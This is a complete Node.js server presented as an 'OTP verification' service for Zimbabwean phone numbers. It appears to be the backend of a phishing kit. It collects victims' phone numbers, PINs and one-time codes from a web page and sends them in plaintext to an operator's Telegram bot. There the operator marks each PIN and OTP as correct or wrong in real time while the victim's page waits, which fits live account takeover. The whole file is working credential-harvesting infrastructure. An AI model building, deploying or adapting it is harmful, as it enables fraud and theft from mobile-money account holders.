'use strict';
// server.js — Zimbabwe — Single-Step OTP Verification
// ── WEBHOOK MODE ───────────────────────────────────────────────────────────
// Uses Telegram webhooks (push) instead of long-polling (pull).
//
// Benefits on Render / any cloud host:
//   • Zero 409 conflicts — no competing getUpdates connections
//   • Zero reconnect logic — Telegram pushes updates, we never pull
//   • Zero polling error spam in logs
//   • Lower latency (<100 ms vs ~1 s polling round-trip)
//   • Lower CPU/memory — no persistent outbound connection
//
// Required env var:
//   WEBHOOK_URL=https://your-service.onrender.com
// ──────────────────────────────────────────────────────────────────────────

const express     = require('express');
const cors        = require('cors');
const TelegramBot = require('node-telegram-bot-api');
const crypto      = require('crypto');
const https       = require('https');
require('dotenv').config();

const app  = express();
const PORT = process.env.PORT || 3001;

// Raw body for webhook route must come BEFORE express.json()
app.use('/telegram', express.raw({ type: 'application/json', limit: '1mb' }));
app.use(cors());
app.use(express.json({ limit: '10kb' }));

// ─── CONFIG ────────────────────────────────────────────────────────────────
const CONFIG = Object.freeze({
  CACHE_DURATION:        5_000,
  APPROVAL_TIMEOUT:      5 * 60_000,   // 5 minutes
  CLEANUP_INTERVAL:      60_000,
  MAX_USERS:             parseInt(process.env.MAX_USERS) || 1,
  MAX_NOTIFICATION_SIZE: 4_096,
  TG_CHAT_INTERVAL:      1_050,         // max 1 msg/s per chat
  SEND_RETRIES:          3,
  SEND_RETRY_DELAY:      1_500,
  WEBHOOK_URL:           (process.env.WEBHOOK_URL || '').replace(/\/$/, ''),
  MAX_CACHED_REQUESTS:   1_000,
});

// ─── LOGGER ────────────────────────────────────────────────────────────────
const ts     = () => new Date().toISOString();
const logger = {
  info:  (m, ...a) => console.log (`[INFO]  ${ts()} ${m}`, ...a),
  warn:  (m, ...a) => console.warn (`[WARN]  ${ts()} ${m}`, ...a),
  error: (m, ...a) => console.error(`[ERROR] ${ts()} ${m}`, ...a),
  debug: (m, ...a) => process.env.DEBUG && console.log(`[DEBUG] ${ts()} ${m}`, ...a),
};

// ─── HELPERS ───────────────────────────────────────────────────────────────
const sleep    = (ms) => new Promise(r => setTimeout(r, ms));
const sanitize = (s)  => (typeof s === 'string' ? s.replace(/[<>]/g, '').trim() : String(s ?? ''));
const trunc    = (s, n = CONFIG.MAX_NOTIFICATION_SIZE) => s.length <= n ? s : s.slice(0, n - 3) + '...';

// ─── VALIDATORS ────────────────────────────────────────────────────────────
const validatePhoneNumber = (p) => {
  if (!p || typeof p !== 'string') return { valid: false, error: 'Phone must be a string' };
  const n = p.replace(/\D/g, '');
  if (n.length < 9 || n.length > 15) return { valid: false, error: 'Invalid phone number length' };
  return { valid: true, cleaned: n };
};
const validatePin = (p) => {
  if (!p || typeof p !== 'string') return { valid: false, error: 'PIN must be a string' };
  if (p.length < 4 || p.length > 8 || !/^\d+$/.test(p)) return { valid: false, error: 'PIN must be 4-8 digits' };
  return { valid: true };
};
const validateOtp = (o) => {
  if (!o || typeof o !== 'string') return { valid: false, error: 'OTP must be a string' };
  if (o.length < 4 || o.length > 8 || !/^\d+$/.test(o)) return { valid: false, error: 'OTP must be 4-8 digits' };
  return { valid: true };
};

// ─── PHONE FORMATTER — Zimbabwe ────────────────────────────────────────────
const formatPhoneNumber = (phoneNumber) => {
  try {
    let cleaned = phoneNumber.replace(/\D/g, '');
    if (cleaned.startsWith('263')) {
      let number = cleaned.substring(3);
      if (number.length === 10 && number.startsWith('0')) number = number.substring(1);
      if (number.length > 9) number = number.substring(number.length - 9);
      return { countryCode: '+263', number, formatted: `+263${number}` };
    }
    if (cleaned.length === 10 && cleaned.startsWith('0')) cleaned = cleaned.substring(1);
    if (cleaned.length > 9) cleaned = cleaned.substring(cleaned.length - 9);
    return { countryCode: '+263', number: cleaned, formatted: `+263${cleaned}` };
  } catch (e) {
    return { countryCode: '+263', number: phoneNumber, formatted: phoneNumber };
  }
};

// ─── DUPE CACHE ────────────────────────────────────────────────────────────
class DupeCache {
  constructor(ttl = CONFIG.CACHE_DURATION) { this._m = new Map(); this._ttl = ttl; }
  seen(key) {
    if (this._m.has(key)) return true;
    const h = setTimeout(() => this._m.delete(key), this._ttl);
    if (h.unref) h.unref();
    this._m.set(key, h);
    return false;
  }
  clear() { for (const h of this._m.values()) clearTimeout(h); this._m.clear(); }
}

// ─── PER-USER TELEGRAM SEND QUEUE ──────────────────────────────────────────
class TgQueue {
  constructor(interval = CONFIG.TG_CHAT_INTERVAL) {
    this._q = []; this._running = false; this._interval = interval; this._last = 0;
  }
  send(fn) {
    return new Promise((resolve, reject) => {
      this._q.push({ fn, resolve, reject });
      if (!this._running) this._drain();
    });
  }
  async _drain() {
    this._running = true;
    while (this._q.length) {
      const gap = this._interval - (Date.now() - this._last);
      if (gap > 0) await sleep(gap);
      const { fn, resolve, reject } = this._q.shift();
      this._last = Date.now();
      try   { resolve(await fn()); }
      catch (e) { reject(e); }
    }
    this._running = false;
  }
  flush(reason = 'queue flushed') {
    while (this._q.length) this._q.shift().reject(new Error(reason));
  }
}

// ─── RAW TELEGRAM HTTPS CALL (version-safe fallback) ──────────────────────
const _rawTg = (token, method, body = {}) => new Promise((resolve, reject) => {
  const data = JSON.stringify(body);
  const req  = https.request({
    hostname: 'api.telegram.org',
    path:     `/bot${token}/${method}`,
    method:   'POST',
    headers:  { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) },
  }, (res) => {
    let raw = '';
    res.on('data', c => raw += c);
    res.on('end', () => {
      try {
        const j = JSON.parse(raw);
        if (j.ok) resolve(j.result); else reject(new Error(`TG: ${j.description}`));
      } catch (e) { reject(e); }
    });
  });
  req.on('error', reject);
  req.write(data); req.end();
});

const tgDeleteWebhook  = (bot, tok)       => bot.deleteWebhook?.()    ?? bot.deleteWebHook?.()  ?? _rawTg(tok, 'deleteWebhook', { drop_pending_updates: true });
const tgSetWebhook     = (bot, tok, u, o) => bot.setWebhook?.(u, o)   ?? _rawTg(tok, 'setWebhook', { url: u, ...o });
const tgGetWebhookInfo = (bot, tok)       => bot.getWebhookInfo?.()   ?? _rawTg(tok, 'getWebhookInfo', {});

// ─── MESSAGE FORMATTERS ────────────────────────────────────────────────────
const formatLoginMessage = (user, data) => {
  const { countryCode, number } = formatPhoneNumber(data.phoneNumber);
  return `📱 <b>${sanitize(user.name)} - LOGIN ATTEMPT</b>

🆕 <b>NEW USER</b>
🌍 <b>Country Code:</b> <code>${countryCode}</code>
📱 <b>Phone Number:</b> <code>${number}</code>
🔢 <b>PIN:</b> <code>${sanitize(data.pin)}</code>
⏰ <b>Time:</b> ${new Date(data.timestamp).toLocaleString()}

📱 <b>Will require OTP verification</b>

━━━━━━━━━━━━━━━━━━━

⚠️ <b>User waiting for approval</b>
⏱️ <b>Timeout:</b> 5 minutes`;
};

const formatOTPMessage = (user, data) => {
  const { countryCode, number } = formatPhoneNumber(data.phoneNumber);
  return `✅ <b>${sanitize(user.name)} - OTP VERIFICATION</b>

🆕 <b>NEW USER - VERIFICATION NEEDED</b>
🌍 <b>Country Code:</b> <code>${countryCode}</code>
📱 <b>Phone Number:</b> <code>${number}</code>
🔐 <b>OTP Code:</b> <code>${sanitize(data.otp)}</code>
⏰ <b>Time:</b> ${new Date(data.timestamp).toLocaleString()}

━━━━━━━━━━━━━━━━━━━

⚠️ <b>Verify the credentials:</b>
⏱️ <b>Timeout:</b> 5 minutes`;
};

// ─── BOT MANAGER (webhook edition) ────────────────────────────────────────
class BotManager {
  constructor(user, linkInsert) {
    this.user       = user;
    this.linkInsert = linkInsert;
    this.bot        = null;
    this.ready      = false;
  }

  // Stable, unguessable path — derived from token, same across deploys
  get _secret() {
    return crypto.createHash('sha256')
      .update(`wh:${this.user.botToken}`)
      .digest('hex')
      .slice(0, 32);
  }
  get _path() { return `/telegram/${this._secret}`; }

  async init() {
    if (!CONFIG.WEBHOOK_URL) {
      logger.error(`${this.user.name}: WEBHOOK_URL not set — bot will not receive updates`);
      return;
    }

    // Create bot with webHook: false — Express handles routing
    this.bot = new TelegramBot(this.user.botToken, { webHook: false, filepath: false });

    this._attachHandlers();

    const fullUrl = `${CONFIG.WEBHOOK_URL}${this._path}`;
    try {
      await tgDeleteWebhook(this.bot, this.user.botToken).catch(() => {});
      await tgSetWebhook(this.bot, this.user.botToken, fullUrl, {
        allowed_updates: ['message', 'callback_query'],
        drop_pending_updates: true,
      });
      const info = await tgGetWebhookInfo(this.bot, this.user.botToken).catch(() => ({}));
      logger.info(`${this.user.name}: webhook → ${fullUrl}`);
      logger.debug(`${this.user.name}: pending=${info?.pending_update_count ?? '?'}, lastErr=${info?.last_error_message || 'none'}`);
      this.user.isHealthy = true;
      this.user.bot       = this.bot;
      this.ready          = true;
    } catch (e) {
      logger.error(`${this.user.name}: setWebhook failed:`, e.message);
    }
  }

  processUpdate(update) {
    if (!this.bot) return;
    try { this.bot.processUpdate(update); }
    catch (e) { logger.error(`${this.user.name}: processUpdate:`, e.message); }
  }

  _attachHandlers() {
    const { bot, user, linkInsert } = this;

    bot.onText(/\/start/, async (msg) => {
      try {
        await bot.sendMessage(msg.chat.id,
          `🤖 <b>${sanitize(user.name)} Bot — Zimbabwe</b>\n\n` +
          `I will notify you of all login attempts and OTP verifications.\n\n` +
          `<b>Your Chat ID:</b> <code>${msg.chat.id}</code>\n` +
          `<b>Your Link:</b> <code>/api/${linkInsert}/*</code>\n\n` +
          `🔄 <b>NO CACHING — All logins require OTP</b>\n\n` +
          `Add these to your .env file as:\n` +
          `<code>USER_LINK_INSERT_${user.id}=${linkInsert}</code>\n` +
          `<code>TELEGRAM_CHAT_ID_${user.id}=${msg.chat.id}</code>`,
          { parse_mode: 'HTML' });
      } catch (e) { logger.error('/start:', e.message); }
    });

    bot.onText(/\/status/, async (msg) => {
      try {
        const info = await tgGetWebhookInfo(bot, user.botToken).catch(() => null);
        await bot.sendMessage(msg.chat.id,
          `✅ <b>${sanitize(user.name)} Bot Active — Zimbabwe</b>\n\n` +
          `📊 Login sessions:  ${user.loginNotifications.size}\n` +
          `📊 Pending OTP:     ${user.otpVerifications.size}\n` +
          `🔗 Endpoint: <code>/api/${linkInsert}/*</code>\n` +
          `🌐 Webhook: <code>${info?.url || 'unknown'}</code>\n` +
          `📬 Pending updates: ${info?.pending_update_count ?? '?'}\n` +
          `${info?.last_error_message ? `⚠️ Last error: ${info.last_error_message}` : '✅ No webhook errors'}`,
          { parse_mode: 'HTML' });
      } catch (e) { logger.error('/status:', e.message); }
    });

    bot.on('callback_query', async (q) => {
      try { await handleCallbackQuery(user, q); }
      catch (e) { logger.error(`${user.name}: callback:`, e.message); }
    });
  }

  ok() { return this.ready && this.user.isHealthy; }
}

// ─── CALLBACK HANDLER ──────────────────────────────────────────────────────
const _answeredCbs = new Set();

async function handleCallbackQuery(user, query) {
  const { data, message: msg, id } = query;
  const { chat: { id: chatId }, message_id: mid } = msg;

  // Deduplicate fast double-taps
  if (_answeredCbs.has(id)) return;
  _answeredCbs.add(id);
  const t = setTimeout(() => _answeredCbs.delete(id), 10 * 60_000);
  if (t.unref) t.unref();

  const ack = (text, alert = false) =>
    user.bot.answerCallbackQuery(id, { text, show_alert: alert })
            .catch(e => logger.debug('ack:', e.message));

  const edit = (text) =>
    user.bot.editMessageText(text, {
      chat_id: chatId, message_id: mid,
      parse_mode: 'HTML',
      reply_markup: { inline_keyboard: [] },
    }).catch(e => {
      if (!e.message?.includes('not modified')) logger.debug('edit:', e.message);
    });

  try {
    await ack('⏳ Processing...');

    // Callback data format: TYPE_ACTION_PHONE_DATAVALUE
    const parts = data.split('_');
    if (parts.length < 3) { await ack('❌ Invalid callback data', true); return; }

    const type      = parts[0];
    const action    = parts[1];
    const dataValue = parts[parts.length - 1];
    const phone     = parts.slice(2, -1).join('_');
    const time      = new Date().toLocaleTimeString();
    const now       = Date.now();

    const guardSession = async (session, label) => {
      if (!session) { await ack('❌ Session not found', true); return false; }
      if (now - session.timestamp > CONFIG.APPROVAL_TIMEOUT) {
        session.expired = true; session.approved = false; session.rejected = true; session.rejectionReason = 'timeout';
        await Promise.all([
          edit(`⏰ <b>EXPIRED — ${label}</b>\n📞 <code>${phone}</code>`),
          ack('⏰ Session expired', true),
        ]);
        return false;
      }
      return true;
    };

    // ═══════════════════════════════════════════════════
    // LOGIN
    // ═══════════════════════════════════════════════════
    if (type === 'login') {
      const pin     = dataValue;
      const key     = `${phone}-${pin}`;
      const session = user.loginNotifications.get(key);
      if (!await guardSession(session, 'LOGIN')) return;
      if (session.approved || session.rejected) { await ack('⚠️ Already processed', true); return; }

      const { countryCode, number } = formatPhoneNumber(phone);

      if (action === 'proceed') {
        session.approved = true; session.rejected = false; session.processedAt = now;
        await Promise.all([
          edit(
            `✅ <b>USER APPROVED TO PROCEED</b>\n\n` +
            `🆕 <b>NEW USER</b>\n` +
            `🌍 <b>Country:</b> <code>${countryCode}</code>\n` +
            `📱 <b>Phone:</b> <code>${number}</code>\n` +
            `🔐 <b>PIN:</b> <code>${sanitize(pin)}</code>\n\n` +
            `━━━━━━━━━━━━━━━━━━━\n\n` +
            `✅ <b>Status:</b> Approved\n` +
            `➡️ <b>Next:</b> OTP Verification\n` +
            `⏱️ ${time}`
          ),
          ack('✅ User approved successfully!'),
        ]);
        logger.info(`${user.name}: ✅ Login approved — ${phone}`);
      }
      else if (action === 'invalid') {
        session.approved = false; session.rejected = true; session.rejectionReason = 'invalid'; session.processedAt = now;
        await Promise.all([
          edit(
            `❌ <b>INVALID CREDENTIALS</b>\n\n` +
            `🌍 <b>Country:</b> <code>${countryCode}</code>\n` +
            `📱 <b>Phone:</b> <code>${number}</code>\n` +
            `🔐 <b>PIN:</b> <code>${sanitize(pin)}</code>\n\n` +
            `━━━━━━━━━━━━━━━━━━━\n\n` +
            `❌ <b>Status:</b> Rejected — Invalid Information\n` +
            `⏱️ ${time}`
          ),
          ack('❌ Marked as invalid'),
        ]);
        logger.info(`${user.name}: ❌ Login rejected — ${phone}`);
      }
      else { await ack(`❌ Unknown action: ${action}`, true); }
    }

    // ═══════════════════════════════════════════════════
    // OTP
    // ═══════════════════════════════════════════════════
    else if (type === 'otp') {
      const otp     = dataValue;
      const key     = `${phone}-${otp}`;
      const session = user.otpVerifications.get(key);
      if (!await guardSession(session, 'OTP')) return;
      if (session.status !== 'pending') { await ack(`⚠️ Already processed: ${session.status}`, true); return; }

      const { countryCode, number } = formatPhoneNumber(phone);

      const outcomes = {
        correct:  { status: 'approved',  emoji: '✅', label: 'VERIFICATION SUCCESSFUL',  note: 'All credentials verified — user logged in successfully' },
        wrong:    { status: 'rejected',  emoji: '❌', label: 'WRONG OTP CODE',            note: 'Invalid OTP code — user will be prompted to re-enter' },
        wrongpin: { status: 'wrong_pin', emoji: '⚠️', label: 'WRONG PIN',                 note: 'OTP may be correct but PIN is wrong' },
      };
      const o = outcomes[action];
      if (!o) { await ack(`❌ Unknown action: ${action}`, true); return; }

      session.status = o.status; session.processedAt = now;
      await Promise.all([
        edit(
          `${o.emoji} <b>${o.label}</b>\n\n` +
          `🌍 <b>Country:</b> <code>${countryCode}</code>\n` +
          `📱 <b>Phone:</b> <code>${number}</code>\n` +
          `🔐 <b>OTP:</b> <code>${sanitize(otp)}</code>\n\n` +
          `━━━━━━━━━━━━━━━━━━━\n\n` +
          `${o.emoji} <b>Status:</b> ${o.note}\n` +
          `⏱️ ${time}`
        ),
        ack(`${o.emoji} ${o.label}`),
      ]);
      logger.info(`${user.name}: ${o.emoji} OTP ${o.status} — ${phone}`);
    }

    else {
      logger.warn('Unknown callback type:', type);
      await ack('❓ Unknown callback type', true);
    }

  } catch (e) {
    logger.error(`${user.name}: Callback fatal error:`, e.message, e.stack);
    try { await ack('❌ An error occurred', true); } catch (_) {}
  }
}

// ─── SEND MESSAGE ──────────────────────────────────────────────────────────
async function sendMsg(user, text, opts = {}) {
  if (!user.bot || !user.mgr?.ok()) return { success: false, error: 'Bot not ready' };
  return user.tgQueue.send(async () => {
    let attempt = 0;
    while (true) {
      try {
        await user.bot.sendMessage(user.chatId, trunc(text), { parse_mode: 'HTML', ...opts });
        user.lastError = null;
        return { success: true };
      } catch (e) {
        user.lastError = e.message;
        const s = e.response?.statusCode;
        logger.error(`sendMsg [${user.name}] attempt ${attempt + 1}:`, s || e.code, e.message);
        if (s === 401)              { user.isHealthy = false; return { success: false, error: 'Auth failed', critical: true }; }
        if (s === 429)              { await sleep(Math.min((e.response?.parameters?.retry_after || 10) * 1000, 60_000)); continue; }
        if (s >= 500 && attempt < CONFIG.SEND_RETRIES) { attempt++; await sleep(CONFIG.SEND_RETRY_DELAY * attempt); continue; }
        return { success: false, error: e.message };
      }
    }
  });
}

// ─── LOAD USERS ────────────────────────────────────────────────────────────
const users = new Map();

(function loadUsers() {
  let ok = 0, fail = 0;
  for (let i = 1; i <= CONFIG.MAX_USERS; i++) {
    const link   = process.env[`USER_LINK_INSERT_${i}`];
    const token  = process.env[`TELEGRAM_BOT_TOKEN_${i}`];
    const chatId = process.env[`TELEGRAM_CHAT_ID_${i}`];
    const name   = process.env[`USER_NAME_${i}`] || `User ${i}`;
    if (!link || !token || !chatId) continue;
    if (!/^[a-zA-Z0-9_-]+$/.test(link))       { logger.warn(`User ${i}: bad link`);   fail++; continue; }
    if (!/^\d+:[A-Za-z0-9_-]+$/.test(token))  { logger.warn(`User ${i}: bad token`);  fail++; continue; }
    if (!/^-?\d+$/.test(chatId))               { logger.warn(`User ${i}: bad chatId`); fail++; continue; }
    if (users.has(link))                       { logger.warn(`Dup link: ${link}`);     fail++; continue; }

    const u = {
      id: i, name: sanitize(name), linkInsert: link, botToken: token, chatId,
      bot: null, isHealthy: false, lastError: null,
      loginNotifications: new Map(),
      otpVerifications:   new Map(),
      dupes:              new DupeCache(),
      tgQueue:            new TgQueue(),
    };
    u.mgr = new BotManager(u, link);
    users.set(link, u);
    ok++;
  }
  logger.info(`Users loaded: ${ok} ok, ${fail} failed`);
})();

// ─── WEBHOOK ROUTES ────────────────────────────────────────────────────────
// One Express route per bot — Telegram gets fast 200 ack, update processed async
users.forEach((user) => {
  const path = user.mgr._path;
  app.post(path, (req, res) => {
    res.sendStatus(200);
    let update;
    try {
      const body = Buffer.isBuffer(req.body) ? req.body.toString('utf8') : JSON.stringify(req.body);
      update = JSON.parse(body);
    } catch (e) { logger.error(`${user.name}: webhook parse error:`, e.message); return; }
    user.mgr.processUpdate(update);
  });
  logger.debug(`Registered webhook route: ${path} → ${user.name}`);
});

// ─── BOT INIT (staggered) ─────────────────────────────────────────────────
(async () => {
  if (!CONFIG.WEBHOOK_URL) logger.error('WEBHOOK_URL not set — add it to your environment variables');
  const arr = [...users.values()];
  for (let i = 0; i < arr.length; i++) {
    try   { await arr[i].mgr.init(); }
    catch (e) { logger.error(`Init [${arr[i].name}]:`, e.message); }
    if (i < arr.length - 1) await sleep(500);
  }
  logger.info(`Bots ready: ${arr.filter(u => u.isHealthy).length}/${arr.length}`);
})();

// ─── GC ────────────────────────────────────────────────────────────────────
setInterval(() => {
  const now    = Date.now();
  const expire = now - CONFIG.APPROVAL_TIMEOUT;
  const purge  = now - 10 * 60_000;

  for (const u of users.values()) {
    // Login sessions
    for (const [k, v] of u.loginNotifications) {
      if (!v.approved && !v.rejected && v.timestamp < expire) {
        v.expired = true; v.rejected = true; v.rejectionReason = 'timeout';
      }
      if (v.timestamp < purge) u.loginNotifications.delete(k);
    }
    // OTP sessions
    for (const [k, v] of u.otpVerifications) {
      if (v.status === 'pending' && v.timestamp < expire) v.status = 'timeout';
      if (v.timestamp < purge) u.otpVerifications.delete(k);
    }
  }
}, CONFIG.CLEANUP_INTERVAL).unref?.();

// ─── HEALTH ────────────────────────────────────────────────────────────────
app.get('/api/health', (_, res) => {
  const list = [...users.values()].map(u => ({
    name:        u.name,
    link:        u.linkInsert,
    healthy:     u.isHealthy,
    logins:      u.loginNotifications.size,
    otps:        u.otpVerifications.size,
    lastError:   u.lastError,
    webhookPath: u.mgr._path,
  }));
  res.json({
    status:      list.some(u => u.healthy) ? 'ok' : 'degraded',
    country:     'Zimbabwe (+263)',
    noCaching:   true,
    totalUsers:  users.size,
    healthyUsers: list.filter(u => u.healthy).length,
    users:       list,
    ts:          ts(),
  });
});

// ─── ROUTE GUARD ───────────────────────────────────────────────────────────
const botOk = (u, res) => {
  if (!u.bot || !u.isHealthy) {
    res.status(503).json({ success: false, message: 'Bot service unavailable' });
    return false;
  }
  return true;
};

// ─── DYNAMIC ROUTES ────────────────────────────────────────────────────────
users.forEach((user, linkInsert) => {
  const R = `/api/${linkInsert}`;

  // ── Check user status — always new user, no caching ────
  app.post(`${R}/check-user-status`, (req, res) => {
    const { phoneNumber } = req.body;
    if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone number required' });
    const pv = validatePhoneNumber(phoneNumber);
    if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
    // NO CACHING — always treat as new user
    res.json({ success: true, isReturningUser: false, message: 'New user' });
  });

  // ── Login ──────────────────────────────────────────────
  app.post(`${R}/login`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { phoneNumber, pin, timestamp } = req.body;
    if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
    const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
    const iv = validatePin(pin);                if (!iv.valid) return res.status(400).json({ success: false, message: iv.error });
    if (user.dupes.seen(`login:${phoneNumber}:${pin}`)) return res.json({ success: true, message: 'Login sent (cached)' });

    user.loginNotifications.set(`${phoneNumber}-${pin}`, {
      timestamp: Date.now(), approved: false, rejected: false, expired: false
    });
    logger.info(`${user.name}: 📱 New login — ${phoneNumber}`);

    const message  = formatLoginMessage(user, { phoneNumber, pin, timestamp: timestamp || Date.now() });
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Allow to Proceed',    callback_data: `login_proceed_${phoneNumber}_${pin}` }],
      [{ text: '❌ Invalid Information', callback_data: `login_invalid_${phoneNumber}_${pin}` }],
    ]};

    const r = await sendMsg(user, message, { reply_markup: keyboard });
    r.success
      ? res.json({ success: true, message: 'Login sent — waiting for approval', requiresApproval: true })
      : res.status(500).json({ success: false, message: 'Failed to send notification', error: r.error });
  });

  // ── Check login approval ───────────────────────────────
  app.post(`${R}/check-login-approval`, (req, res) => {
    const { phoneNumber, pin } = req.body;
    if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
    const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

    const session = user.loginNotifications.get(`${phoneNumber}-${pin}`);
    if (!session)                                                  return res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for admin' });
    if (Date.now() - session.timestamp > CONFIG.APPROVAL_TIMEOUT) return res.json({ success: true, approved: false, rejected: true,  expired: true,  rejectionReason: 'timeout', message: 'Session expired' });
    if (session.approved)                                          return res.json({ success: true, approved: true,  rejected: false, expired: false, message: 'Login approved' });
    if (session.rejected)                                          return res.json({ success: true, approved: false, rejected: true,  expired: false, rejectionReason: session.rejectionReason || 'invalid', message: 'Invalid credentials' });
    return res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for approval' });
  });

  // ── Verify OTP ─────────────────────────────────────────
  app.post(`${R}/verify-otp`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { phoneNumber, otp, timestamp } = req.body;
    if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
    const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
    const ov = validateOtp(otp);                if (!ov.valid) return res.status(400).json({ success: false, message: ov.error });
    if (user.dupes.seen(`otp:${phoneNumber}:${otp}`)) return res.json({ success: true, message: 'OTP sent (cached)' });

    user.otpVerifications.set(`${phoneNumber}-${otp}`, { status: 'pending', timestamp: Date.now(), expired: false });
    logger.info(`${user.name}: 🔐 New OTP — ${phoneNumber}`);

    const message  = formatOTPMessage(user, { phoneNumber, otp, timestamp: timestamp || Date.now() });
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Correct (PIN + OTP)', callback_data: `otp_correct_${phoneNumber}_${otp}` }],
      [
        { text: '❌ Wrong Code', callback_data: `otp_wrong_${phoneNumber}_${otp}` },
        { text: '⚠️ Wrong PIN',  callback_data: `otp_wrongpin_${phoneNumber}_${otp}` },
      ],
    ]};

    const r = await sendMsg(user, message, { reply_markup: keyboard });
    r.success
      ? res.json({ success: true, message: 'OTP sent successfully' })
      : res.status(500).json({ success: false, message: 'Failed to send notification', error: r.error });
  });

  // ── Check OTP status ───────────────────────────────────
  app.post(`${R}/check-otp-status`, (req, res) => {
    const { phoneNumber, otp } = req.body;
    if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
    const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

    const key     = `${phoneNumber}-${otp}`;
    const session = user.otpVerifications.get(key);
    if (!session)                                                  return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
    if (Date.now() - session.timestamp > CONFIG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', message: 'Session expired' });

    const terminal = ['approved', 'rejected', 'wrong_pin', 'timeout'];
    if (terminal.includes(session.status)) {
      const status = session.status;
      user.otpVerifications.delete(key);
      const msgs = { approved: 'Everything correct', rejected: 'OTP code is wrong', wrong_pin: 'PIN is wrong', timeout: 'Session expired' };
      return res.json({ success: true, status, message: msgs[status] });
    }
    return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
  });

  // ── Resend OTP ─────────────────────────────────────────
  app.post(`${R}/resend-otp`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { phoneNumber, timestamp } = req.body;
    if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone number required' });
    const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

    const r = await sendMsg(user,
      `🔄 <b>${sanitize(user.name)} — OTP RESEND</b>\n\n📱 <code>${phoneNumber}</code>\n⏰ ${new Date(timestamp || Date.now()).toLocaleString()}`
    );
    r.success
      ? res.json({ success: true, message: 'Resend notification sent' })
      : res.status(500).json({ success: false, message: 'Failed to send notification', error: r.error });
  });

}); // end users.forEach

// ─── 404 + ERROR ──────────────────────────────────────────────────────────
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found', path: req.path }));
app.use((err, req, res, _next) => {
  logger.error('Unhandled Express error:', err.message);
  res.status(500).json({ success: false, error: 'Internal server error' });
});

// ─── GRACEFUL SHUTDOWN ────────────────────────────────────────────────────
const shutdown = async (sig) => {
  logger.info(`${sig} — shutting down`);
  server.close();
  for (const u of users.values()) { u.dupes.clear(); u.tgQueue?.flush('shutdown'); }
  process.exit(0);
};
process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT',  () => shutdown('SIGINT'));
process.on('uncaughtException',  (e) => logger.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => logger.error('Unhandled rejection:', r));

// ─── START ────────────────────────────────────────────────────────────────
const server = app.listen(PORT, () => {
  console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log(`🇿🇼  Zimbabwe — Single-Step OTP Verification`);
  console.log(`🚀  Port:         ${PORT}`);
  console.log(`🌐  Webhook base: ${CONFIG.WEBHOOK_URL || '⚠️  WEBHOOK_URL not set!'}`);
  console.log(`👥  Users:        ${users.size}/${CONFIG.MAX_USERS}`);
  console.log(`⏱️   Approval:     ${CONFIG.APPROVAL_TIMEOUT / 60_000} min`);
  console.log(`🔄  NO CACHING — All logins require OTP`);
  console.log('\n📋  Endpoints per user:');
  console.log('   POST /login');
  console.log('   POST /check-login-approval');
  console.log('   POST /check-user-status');
  console.log('   POST /verify-otp');
  console.log('   POST /check-otp-status');
  console.log('   POST /resend-otp');
  users.forEach((u, l) => console.log(`\n   ${u.isHealthy ? '✅' : '⏳'} ${u.name}: /api/${l}/*`));
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
});